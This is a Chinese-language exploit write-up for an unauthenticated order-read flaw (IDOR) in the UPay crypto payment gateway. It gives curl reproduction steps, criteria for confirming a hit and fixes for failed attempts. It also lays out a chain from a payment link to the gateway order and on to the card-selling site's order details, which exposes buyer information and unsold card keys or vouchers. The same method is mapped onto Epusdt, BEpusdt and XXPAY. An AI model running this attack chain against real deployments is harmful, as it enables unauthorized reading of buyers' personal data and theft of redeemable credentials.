# UPay 自研虚拟币收款网关 —— /api/checkout/{orderId} 无鉴权读订单

## 一、产品指纹与接口面

- 网关根路径 GET / 返回 SPA 外壳，title = "UPay"；GET /api/state 返回：
  ```json
  {"db":null,"bot":"ready","domain":"https://<gateway>","queue":null,"ready":true,"title":"UPay","username":"<tg_bot_name>"}
  ```
  其中 ready=true 表示实例已初始化，username 是该实例绑定的 Telegram 机器人用户名。
- 前端把订单页做成 `/checkout/<orderId>`，所有数据来自下面这几个 REST 接口：
  | 接口 | 作用 |
  |---|---|
  | GET /api/checkout/{orderId} | 订单 + 商户 + 支付选项 |
  | GET /api/checkout/{orderId}/status | 轮询支付状态 |
  | GET /api/state | 实例元信息 |

## 二、漏洞本质

这三个接口**没有任何鉴权**：不带 Cookie、不带 Authorization、不带签名，也不校验 orderId 与请求者的归属关系。服务端把 orderId 当主键直查数据库并整包返回。

orderId 是 20 位 base62（大小写敏感）随机串，不是自增 ID，不能顺序枚举；但它在正常业务流程中**必然外泄**：
- 发卡站下单接口返回的 `payment.url` / 收银台跳转链接里直接带；
- 用户支付页 URL、支付二维码内容、订单回跳地址里都含；
- 商户侧日志/客服工单截图里也常出现。

所以这条属于「拿到链接即读单」的 IDOR 型未授权，而不是爆破型。

## 三、复现

```bash
G=https://<gateway>
OID=<20位base62的orderId>

# ① 读订单（核心）
curl -sk "$G/api/checkout/$OID"
```

返回结构（字段名固定，值为示例形态）：

```json
{
  "fastConfirm": false,
  "merchant": {
    "id": "<merchant_uuid>",
    "name": "<merchant_name>"
  },
  "options": [ ... ],
  "order": {
    "amount": 13.6,
    "currency": "CNY",
    "id": "<orderId>",
    "merchantId": "<merchant_uuid>",
    "merchantNo": "<发卡站真实订单号>",
    "returnUrl": "https://<发卡站>/payment-result?orderNo=<发卡站真实订单号>",
    "status": "pending"
  }
}
```

```bash
# ② 状态轮询（同样匿名，返回同结构 + paidAt）
curl -sk "$G/api/checkout/$OID/status"

# ③ 阴性对照：随机 orderId
curl -sk "$G/api/checkout/ZZZZZZZZZZZZZZZZZZZZ"
# → HTTP 404  {"error":{"key":"errors.order_not_found","params":{}}}

# ④ 实例元信息
curl -sk "$G/api/state"
```

## 四、判据

1. **正判**：`/api/checkout/{真实orderId}` → HTTP 200 + `application/json`，且 body 里同时有 `merchant.id`、`order.merchantNo`、`order.amount`、`order.returnUrl`。
2. **真数据证明**：换一个同长度但随机的 orderId → 404 + `errors.order_not_found`（专用错误码说明是直查库，不是前端兜底）。
3. **假阳性排除**：如果 200 但返回 HTML / SPA 外壳 / 空 JSON，属于 CDN 或前端路由回落，不成立。
4. `merchantNo` 与 `returnUrl` 里的 `orderNo` 通常一致 —— 这就是发卡站的真实订单号，是下一步的入口。

## 五、串联价值（为什么要读这张单）

`order.merchantNo` = 发卡站订单号，可直接拼到发卡站的匿名订单详情接口上（如 `GET /detail-order-sn/{sn}`、`/bill/{sn}` 一类），从而读到买家信息、商品、金额，以及**未售出卡密/兑换凭证区**。也就是说：

> 支付链接 → 网关订单 → 商户订单号 → 发卡站整单（含凭证）

这条链把「支付网关未授权」升级为「凭证泄露」，所以定 high。

## 六、失败常见原因

| 现象 | 原因 |
|---|---|
| 404 order_not_found | orderId 抄错（base62 大小写敏感）/ 位数不对 / 订单已被清理 |
| 200 但是 HTML 外壳 | 打到了前端站点而不是 API 域名，或 CDN 把 /api/* 回落了 |
| TLS/代理报错 | 本机系统代理把请求送到别的 CF 边缘，用 `--noproxy '*'` 或 `--resolve` 直连 |
| 域名打不开 | 同一套 UPay 代码部署在多商户域名下，从发卡站的 `payment.url` 里取当次真实域名 |

## 七、同类网关对照

| 网关 | 未授权读单接口 | 单号格式 |
|---|---|---|
| UPay（本条） | GET /api/checkout/{orderId}、/status、/api/state | 20 位 base62 |
| Epusdt | GET /pay/checkout-counter/{trade_id}、/pay/check-status/{trade_id} | YYYYMMDD+unix秒+微秒 |
| BEpusdt | POST /api/v1/pay/info {"trade_id":...} | 18 位 base62 |
| XXPAY | GET /api/linked/{orderNo}（存在性 oracle） | 前缀 T/S |

打法一致：先在发卡站下单拿支付链接 → 抠出网关单号 → 网关匿名读单 → 拿商户订单号 → 回打发卡站订单详情。